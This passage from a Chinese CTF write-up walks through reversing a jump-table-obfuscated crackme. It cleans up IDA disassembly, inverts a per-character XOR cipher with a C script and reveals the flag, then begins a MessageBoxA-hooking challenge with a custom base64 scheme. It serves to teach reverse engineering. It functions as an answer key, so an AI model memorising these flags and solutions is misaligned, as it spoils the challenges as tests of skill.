.text:00006421AC80E254 mov     rax, [rsp+rbx*8+0]
.text:00006421AC80E258 lea     ebx, [r14-1]
.text:00006421AC80E25C jmp     rax
.text:00006421AC80E25C
.text:00006421AC80E1C0 endbr64
.text:00006421AC80E1C4 test    ebp, ebp
.text:00006421AC80E1C6 jnz     loc_6421AC80E25E
.text:00006421AC80E1C6
.text:00006421AC80E1CC lea     rdi, s                          ; s
.text:00006421AC80E1D3 call    _puts
.text:00006421AC80E1D3
.text:00006421AC80E1D8 jmp     short loc_6421AC80E17C
.text:00006421AC80E1C4 test    ebp, ebp
.text:00006421AC80E1C6 jnz     loc_6421AC80E25E                ;失败
.text:00006421AC80E1C6
.text:00006421AC80E1CC lea     rdi, aFlag                      ; s
.text:00006421AC80E1D3 call    _puts
.text:00006421AC80E1D3
.text:00006421AC80E1D8 jmp     short loc_6421AC80E17C
```

稍微整理一下：

```
.text:00006421AC80E0C0 endbr64
.text:00006421AC80E0C4 push    r15
.text:00006421AC80E0C6 lea     rdx, sub_6421AC80E220
.text:00006421AC80E0CD lea     rcx, sub_6421AC80E200
.text:00006421AC80E0D4 push    r14
.text:00006421AC80E0D6 lea     rsi, sub_6421AC80E1C0
.text:00006421AC80E0DD mov     r14d, 2
.text:00006421AC80E0E3 lea     r15, unk_6421AC80F310
.text:00006421AC80E0EA push    r13
.text:00006421AC80E0EC lea     r13, a99s                       ; "%99s"
.text:00006421AC80E0F3 push    r12
.text:00006421AC80E0F5 lea     r12, unk_6421AC80F118
.text:00006421AC80E0FC push    rbp
.text:00006421AC80E0FD push    rbx
.text:00006421AC80E0FE lea     ebx, [r14-1]
.text:00006421AC80E102 sub     rsp, 0B8h
.text:00006421AC80E109 mov     rax, fs:28h
.text:00006421AC80E112 mov     [rsp+0E8h+var_40], rax
.text:00006421AC80E11A lea     rax, sub_6421AC80E160
.text:00006421AC80E121 mov     [rsp+0E8h+var_E0], rdx
.text:00006421AC80E126 lea     rdx, sub_6421AC80E1E0
.text:00006421AC80E12D mov     [rsp+0E8h+var_D8], rcx
.text:00006421AC80E132 lea     rcx, sub_6421AC80E240
.text:00006421AC80E139 mov     [rsp+0E8h+var_D0], rdx
.text:00006421AC80E13E lea     rdx, sub_6421AC80E190
.text:00006421AC80E145 mov     [rsp+0E8h+var_C8], rcx
.text:00006421AC80E14A mov     [rsp+0E8h+var_C0], rsi
.text:00006421AC80E14F mov     [rsp+0E8h+var_B8], rdx
.text:00006421AC80E154 mov     [rsp+0E8h+var_E8], rax
.text:00006421AC80E164 lea     rsi, [rsp+arg_38]
.text:00006421AC80E169 mov     ecx, 0Ch
.text:00006421AC80E16E xor     eax, eax
.text:00006421AC80E170 mov     rdi, rsi
.text:00006421AC80E173 rep stosq
.text:00006421AC80E176 mov     dword ptr [rdi], 0
.text:00006421AC80E184 lea     ebx, [r14-1]
.text:00006421AC80E224 lea     rdi, byte_6421AC80F008          ; s
.text:00006421AC80E22F call    _puts
.text:00006421AC80E238 lea     ebx, [r14-1]
.text:00006421AC80E204 mov     rdi, r12                        ; s
.text:00006421AC80E20B call    _puts
.text:00006421AC80E214 lea     ebx, [r14-1]
.text:00006421AC80E1E4 xor     eax, eax
.text:00006421AC80E1E6 lea     rsi, [rsp+arg_38]
.text:00006421AC80E1EB mov     rdi, r13
.text:00006421AC80E1EE call    ___isoc99_scanf
.text:00006421AC80E184 lea     ebx, [r14-1]
.text:00006421AC80E244 lea     rdi, [rsp+arg_38]
.text:00006421AC80E24D call    check
.text:00006421AC80E252 mov     ebp, eax
.text:00006421AC80E258 lea     ebx, [r14-1]
.text:00006421AC80E1C4 test    ebp, ebp
.text:00006421AC80E1C6 jnz     loc_6421AC80E25E
.text:00006421AC80E1CC lea     rdi, s                          ; s
.text:00006421AC80E1D3 call    _puts
.text:00006421AC80E1D8 jmp     short loc_6421AC80E17C
.text:00006421AC80E1C4 test    ebp, ebp
.text:00006421AC80E1C6 jnz     loc_6421AC80E25E                ;失败
.text:00006421AC80E1CC lea     rdi, aFlag                      ; s
.text:00006421AC80E1D3 call    _puts
.text:00006421AC80E1D8 jmp     short loc_6421AC80E17C
```

那主函数就是读取字符串调用check了，那接下来看看check：

```
.text:00005B722EBF7480 endbr64
.text:00005B722EBF7484 push    r15
.text:00005B722EBF7486 lea     rcx, sub_5B722EBF7540
.text:00005B722EBF748D lea     rdx, sub_5B722EBF7560
.text:00005B722EBF7494 mov     r15d, 2
.text:00005B722EBF749A push    r14
.text:00005B722EBF749C lea     r14d, [r15-1]
.text:00005B722EBF74A0 push    r13
.text:00005B722EBF74A2 lea     r13, ans
.text:00005B722EBF74A9 push    r12
.text:00005B722EBF74AB mov     r12, rdi
.text:00005B722EBF74AE push    rbp
.text:00005B722EBF74AF push    rbx
.text:00005B722EBF74B0 sub     rsp, 38h
.text:00005B722EBF74B4 mov     rax, fs:28h
.text:00005B722EBF74BD mov     [rsp+68h+var_40], rax
.text:00005B722EBF74C2 lea     rax, sub_5B722EBF74E8
.text:00005B722EBF74C9 mov     [rsp+68h+var_60], rcx
.text:00005B722EBF74CE lea     rcx, sub_5B722EBF7510
.text:00005B722EBF74D5 mov     [rsp+68h+var_58], rdx
.text:00005B722EBF74DA mov     [rsp+68h+var_50], rcx
.text:00005B722EBF74DF mov     [rsp+68h+var_68], rax
.text:00005B722EBF74E3 jmp     rax
.text:00005B722EBF74E8 endbr64
.text:00005B722EBF74EC mov     rdi, r12                        ; s
.text:00005B722EBF74EF call    _strlen
.text:00005B722EBF74EF
.text:00005B722EBF74F4 cmp     rax, 30h ; '0'
.text:00005B722EBF74F8 jnz     loc_5B722EBF7598
.text:00005B722EBF74FE mov     rax, [rsp+r14*8+0]
.text:00005B722EBF7502 add     r15d, 1
.text:00005B722EBF7506 lea     r14d, [r15-1]
.text:00005B722EBF750A jmp     rax
.text:00005B722EBF7540 endbr64
.text:00005B722EBF7544 mov     rax, [rsp+r14*8+0]
.text:00005B722EBF7548 add     r15d, 1
.text:00005B722EBF754C mov     ebp, 1
.text:00005B722EBF7551 lea     r14d, [r15-1]
.text:00005B722EBF7555 jmp     rax
.text:00005B722EBF7560 endbr64
.text:00005B722EBF7564 xor     ebx, ebx
.text:00005B722EBF7566 db      2Eh
.text:00005B722EBF7566 nop     word ptr [rax+rax+00000000h]
.text:00005B722EBF7566
.text:00005B722EBF7570
.text:00005B722EBF7570 loc_5B722EBF7570:                       ; CODE XREF: sub_5B722EBF7560+31↓j
.text:00005B722EBF7570 movzx   edi, byte ptr [r12+rbx]
.text:00005B722EBF7575 mov     esi, ebx
.text:00005B722EBF7577 call    enc
.text:00005B722EBF7577
.text:00005B722EBF757C cmp     [r13+rbx+0], al
.text:00005B722EBF7581 setz    al
.text:00005B722EBF7584 add     rbx, 1
.text:00005B722EBF7588 movzx   eax, al
.text:00005B722EBF758B and     ebp, eax
.text:00005B722EBF758D cmp     rbx, 30h ; '0'
.text:00005B722EBF7591 jnz     short loc_5B722EBF7570
.text:00005B722EBF7591
.text:00005B722EBF7593 jmp     loc_5B722EBF74FE
.text:00005B722EBF74FE mov     rax, [rsp+r14*8+0]
.text:00005B722EBF7502 add     r15d, 1
.text:00005B722EBF7506 lea     r14d, [r15-1]
.text:00005B722EBF750A jmp     rax
.text:00005B722EBF7510 endbr64
.text:00005B722EBF7514 xor     eax, eax
.text:00005B722EBF7516 test    ebp, ebp
.text:00005B722EBF7518 setz    al
.text:00005B722EBF751B mov     rdx, [rsp+arg_20]
.text:00005B722EBF7520 sub     rdx, fs:28h
.text:00005B722EBF7529 jnz     short loc_5B722EBF75A2
.text:00005B722EBF7529
.text:00005B722EBF752B add     rsp, 38h
.text:00005B722EBF752F pop     rbx
.text:00005B722EBF7530 pop     rbp
.text:00005B722EBF7531 pop     r12
.text:00005B722EBF7533 pop     r13
.text:00005B722EBF7535 pop     r14
.text:00005B722EBF7537 pop     r15
.text:00005B722EBF7539 retn
```

整理一下：

```
.text:00005B722EBF7480 endbr64
.text:00005B722EBF7484 push    r15
.text:00005B722EBF7486 lea     rcx, sub_5B722EBF7540
.text:00005B722EBF748D lea     rdx, sub_5B722EBF7560
.text:00005B722EBF7494 mov     r15d, 2
.text:00005B722EBF749A push    r14
.text:00005B722EBF749C lea     r14d, [r15-1]
.text:00005B722EBF74A0 push    r13
.text:00005B722EBF74A2 lea     r13, ans
.text:00005B722EBF74A9 push    r12
.text:00005B722EBF74AB mov     r12, rdi
.text:00005B722EBF74AE push    rbp
.text:00005B722EBF74AF push    rbx
.text:00005B722EBF74B0 sub     rsp, 38h
.text:00005B722EBF74B4 mov     rax, fs:28h
.text:00005B722EBF74BD mov     [rsp+68h+var_40], rax
.text:00005B722EBF74C2 lea     rax, sub_5B722EBF74E8
.text:00005B722EBF74C9 mov     [rsp+68h+var_60], rcx
.text:00005B722EBF74CE lea     rcx, sub_5B722EBF7510
.text:00005B722EBF74D5 mov     [rsp+68h+var_58], rdx
.text:00005B722EBF74DA mov     [rsp+68h+var_50], rcx
.text:00005B722EBF74DF mov     [rsp+68h+var_68], rax
.text:00005B722EBF74EC mov     rdi, r12                        ; s
.text:00005B722EBF74EF call    _strlen
.text:00005B722EBF754C mov     ebp, 1
.text:00005B722EBF7564 xor     ebx, ebx
.text:00005B722EBF7566
.text:00005B722EBF7570
.text:00005B722EBF7570 loc_5B722EBF7570:                       ; CODE XREF: sub_5B722EBF7560+31↓j
.text:00005B722EBF7570 movzx   edi, byte ptr [r12+rbx]
.text:00005B722EBF7575 mov     esi, ebx
.text:00005B722EBF7577 call    enc
.text:00005B722EBF7577
.text:00005B722EBF757C cmp     [r13+rbx+0], al
.text:00005B722EBF7581 setz    al
.text:00005B722EBF7584 add     rbx, 1
.text:00005B722EBF7588 movzx   eax, al
.text:00005B722EBF758B and     ebp, eax
.text:00005B722EBF758D cmp     rbx, 30h ; '0'
.text:00005B722EBF7591 jnz     short loc_5B722EBF7570
.text:00005B722EBF7514 xor     eax, eax
.text:00005B722EBF7516 test    ebp, ebp
.text:00005B722EBF7518 setz    al
.text:00005B722EBF751B mov     rdx, [rsp+arg_20]
.text:00005B722EBF7520 sub     rdx, fs:28h
.text:00005B722EBF7529 jnz     short loc_5B722EBF75A2
.text:00005B722EBF7529
.text:00005B722EBF752B add     rsp, 38h
.text:00005B722EBF752F pop     rbx
.text:00005B722EBF7530 pop     rbp
.text:00005B722EBF7531 pop     r12
.text:00005B722EBF7533 pop     r13
.text:00005B722EBF7535 pop     r14
.text:00005B722EBF7537 pop     r15
.text:00005B722EBF7539 retn
```

合着挨个字符enc啊，字符串在r12里，每次和下标esi一起传入enc里，然后返回加密的字符和r13的字符串比较，这加密方式 有点难崩，不过还是可以把enc flag给提出来：

![](./images/92.webp)

```python
enc=[0x69,0x58,0x61,0x63,0x67,0x4c,0x4d,0x32,0x98,0x20,0x4d,0x51,0x7b,0x25,0x75,0x51,0xa3,0x58,0x60,0x72,0x42,0x62,0x67,0x66,0x37,0x6c,0x30,0x46,0x66,0x4f,0x5d,0x03,0x5d,0xa4,0x66,0x01,0x43,0x68,0x7d,0x7c,0x55,0x4f,0x7a,0x3f,0x6c,0x12,0x21,0x09]
```

然后研究enc函数：

整理前：

```
.text:00005A1A610BD360 endbr64
.text:00005A1A610BD364 sub     rsp, 48h
.text:00005A1A610BD368 lea     rcx, sub_5A1A610BD460
.text:00005A1A610BD36F mov     edx, 2
.text:00005A1A610BD374 movsxd  r10, esi
.text:00005A1A610BD377 mov     rax, fs:28h
.text:00005A1A610BD380 mov     [rsp+48h+var_10], rax
.text:00005A1A610BD385 xor     eax, eax
.text:00005A1A610BD387 lea     rax, sub_5A1A610BD448
.text:00005A1A610BD38E mov     [rsp+48h+var_48], rcx
.text:00005A1A610BD392 add     esi, 6
.text:00005A1A610BD395 mov     [rsp+48h+var_40], rax
.text:00005A1A610BD39A lea     rax, sub_5A1A610BD430
.text:00005A1A610BD3A1 lea     r11, key                        ; "i_have_get_shell_but_where_is_you_my_de"...
.text:00005A1A610BD3A8 mov     [rsp+48h+var_38], rax
.text:00005A1A610BD3AD lea     rax, sub_5A1A610BD418
.text:00005A1A610BD3B4 mov     [rsp+48h+var_30], rax
.text:00005A1A610BD3B9 lea     rax, sub_5A1A610BD400
.text:00005A1A610BD3C0 mov     [rsp+48h+var_28], rax
.text:00005A1A610BD3C5 lea     rax, sub_5A1A610BD3E0
.text:00005A1A610BD3CC mov     [rsp+48h+var_20], rax
.text:00005A1A610BD3D1 lea     eax, [rdx-1]
.text:00005A1A610BD3D4 jmp     rcx
.text:00005A1A610BD460 endbr64
.text:00005A1A610BD464 mov     rcx, [rsp+rax*8+0]
.text:00005A1A610BD468 add     edx, 1
.text:00005A1A610BD46B mov     r8d, edi
.text:00005A1A610BD46E lea     eax, [rdx-1]
.text:00005A1A610BD471 jmp     rcx
.text:00005A1A610BD448 endbr64
.text:00005A1A610BD44C mov     rcx, [rsp+rax*8+0]
.text:00005A1A610BD450 xor     r8d, esi
.text:00005A1A610BD453 add     edx, 1
.text:00005A1A610BD456 xor     r8d, 66h
.text:00005A1A610BD45A lea     eax, [rdx-1]
.text:00005A1A610BD45D jmp     rcx
.text:00005A1A610BD430 endbr64
.text:00005A1A610BD434 mov     rcx, [rsp+rax*8+0]
.text:00005A1A610BD438 add     edx, 1
.text:00005A1A610BD43B sub     r8d, 6
.text:00005A1A610BD43F lea     eax, [rdx-1]
.text:00005A1A610BD442 jmp     rcx
.text:00005A1A610BD418 endbr64
.text:00005A1A610BD41C mov     rcx, [rsp+rax*8+0]
.text:00005A1A610BD420 add     edx, 1
.text:00005A1A610BD423 movzx   r9d, byte ptr [r11+r10]
.text:00005A1A610BD428 lea     eax, [rdx-1]
.text:00005A1A610BD42B jmp     rcx
.text:00005A1A610BD400 endbr64
.text:00005A1A610BD404 mov     rcx, [rsp+rax*8+0]
.text:00005A1A610BD408 add     edx, 1
.text:00005A1A610BD40B xor     r8d, r9d
.text:00005A1A610BD40E lea     eax, [rdx-1]
.text:00005A1A610BD411 jmp     rcx
.text:00005A1A610BD3E0 endbr64
.text:00005A1A610BD3E4 mov     rax, [rsp+arg_30]
.text:00005A1A610BD3E9 sub     rax, fs:28h
.text:00005A1A610BD3F2 jnz     short loc_5A1A610BD473
.text:00005A1A610BD3F2
.text:00005A1A610BD3F4 mov     eax, r8d
.text:00005A1A610BD3F7 add     rsp, 48h
.text:00005A1A610BD3FB retn
```

整理后

```
.text:00005A1A610BD360 endbr64
.text:00005A1A610BD364 sub     rsp, 48h
.text:00005A1A610BD368 lea     rcx, sub_5A1A610BD460
.text:00005A1A610BD36F mov     edx, 2
.text:00005A1A610BD374 movsxd  r10, esi
.text:00005A1A610BD377 mov     rax, fs:28h
.text:00005A1A610BD380 mov     [rsp+48h+var_10], rax
.text:00005A1A610BD385 xor     eax, eax
.text:00005A1A610BD387 lea     rax, sub_5A1A610BD448
.text:00005A1A610BD38E mov     [rsp+48h+var_48], rcx
.text:00005A1A610BD392 add     esi, 6
.text:00005A1A610BD395 mov     [rsp+48h+var_40], rax
.text:00005A1A610BD39A lea     rax, sub_5A1A610BD430
.text:00005A1A610BD3A1 lea     r11, key                        ; "i_have_get_shell_but_where_is_you_my_de"...
.text:00005A1A610BD3A8 mov     [rsp+48h+var_38], rax
.text:00005A1A610BD3AD lea     rax, sub_5A1A610BD418
.text:00005A1A610BD3B4 mov     [rsp+48h+var_30], rax
.text:00005A1A610BD3B9 lea     rax, sub_5A1A610BD400
.text:00005A1A610BD3C0 mov     [rsp+48h+var_28], rax
.text:00005A1A610BD3C5 lea     rax, sub_5A1A610BD3E0
.text:00005A1A610BD3CC mov     [rsp+48h+var_20], rax
.text:00005A1A610BD46B mov     r8d, edi
.text:00005A1A610BD450 xor     r8d, esi
.text:00005A1A610BD456 xor     r8d, 66h
.text:00005A1A610BD43B sub     r8d, 6
.text:00005A1A610BD423 movzx   r9d, byte ptr [r11+r10]
.text:00005A1A610BD40B xor     r8d, r9d
.text:00005A1A610BD3E4 mov     rax, [rsp+arg_30]
.text:00005A1A610BD3E9 sub     rax, fs:28h
.text:00005A1A610BD3F2 jnz     short loc_5A1A610BD473
.text:00005A1A610BD3F2
.text:00005A1A610BD3F4 mov     eax, r8d
.text:00005A1A610BD3F7 add     rsp, 48h
.text:00005A1A610BD3FB retn
```

其中rdi是输入的字符c，rsi是输入的下表i

那操作就是

```
add esi, 6
mov r8d,edi
xor r8d,esi
xor r8d,66h
sub r8d, 6
movzx r9d, byte ptr [key+rsi]
xor r8d, r9d
mov eax, r8d
```

只要逆过来就是

```python
r8d=enc^key[i]
r8d=r8d+6
r8d=r8d^0x66
r8d=r8d^(i+6)
c=r8d
```

因此写出脚本：

```c++
#include<stdio.h>
#include<stdint.h>
int main(){
	uint8_t enc[] = {0x69,0x58,0x61,0x63,0x67,0x4c,0x4d,0x32,0x98,0x20,0x4d,0x51,0x7b,0x25,0x75,0x51,0xa3,0x58,0x60,0x72,0x42,0x62,0x67,0x66,0x37,0x6c,0x30,0x46,0x66,0x4f,0x5d,0x03,0x5d,0xa4,0x66,0x01,0x43,0x68,0x7d,0x7c,0x55,0x4f,0x7a,0x3f,0x6c,0x12,0x21,0x09};
	const char* key = "i_have_get_shell_but_where_is_you_my_dear_baby!!";
	for(int i=0;i<48;i++){
		enc[i]=((enc[i]^key[i])+6)^0x66^(i+6);
	}
	printf("%s",enc);
	return 0;
}
```

得到flag:flag{Br0k3n_m3m0r1es_for3v3r_Sh1n@_1n_The_H3@$T}

```
亲爱的：当你看到这个的时候，我想说我们是时候该分开了，嗯怎么说呢，我开始发现我们根本不是一个圈子的人，无论是哪个节假日，你都一个人守在电脑前看着所谓的赛，我。。。。其实。。。
哎，对不起，我。。。这里一定存在修复好感情的方法，我要穿越时空，对，我要改变，我。。。我记得时空机的flag是：flag{Br0k****,草，是啥？
flag{Br0k3n_m3m0r1es_for3v3r_Sh1n@_1n_The_H3@$T}
这么多年了，这个flag我早就记得了，我知道时空机压根不存在，这也只是我的幻想罢了，已经回不去了。。。（在你忙的时候别忘记陪陪那个你在乎的人，我失去过，我也尝试过，但是世上没有时空机）你拿到flag了，高兴点，你赢了
```

太痛了啊

### 5.23. 舔狗四部曲–我的白月光

![](./images/93.png)

那就逆向看看罢，这个程序好像一开始hook了MessageBoxA，改成了sub_7FF798211470，所以才会有那死循环弹窗：

![](./images/94.webp)

那为啥这么做呢，因为他在上面刚解密了一第二部分flag（所以我才要动调啊 他那mm_load我看不懂啊）：

![](./images/95.webp)

找到rsp也就能找到他留的信息了，把他提取出来：

![](./images/96.webp)

```
please do not try to find her she do not belong to ago memories i will give you some flags:i8_a_k3y_and now go back please!
```

啊这 我要是go back了就要往下看了哦~

![](./images/97.webp)

后面通过MessageBoxA手搓01可还行，而且说实话那个base64算法我到现在也没看懂，但是我动调找到规律了，

他依然是每4个b64后字符对应先前的3个字符，但是每4个b64字符都被reverse了一下，然后加密的字符串好像又被reverse了一下，总之靠着b64，from hex和reverse的排列组合，我把这段明文解出来了：

![](./images/98.webp)

那么最后的flag是：flag{L0v3_i8_a_k3y_and_memory_never_go_done_finally_thankyou_xiaowangtongxue}

![](./images/99.png)
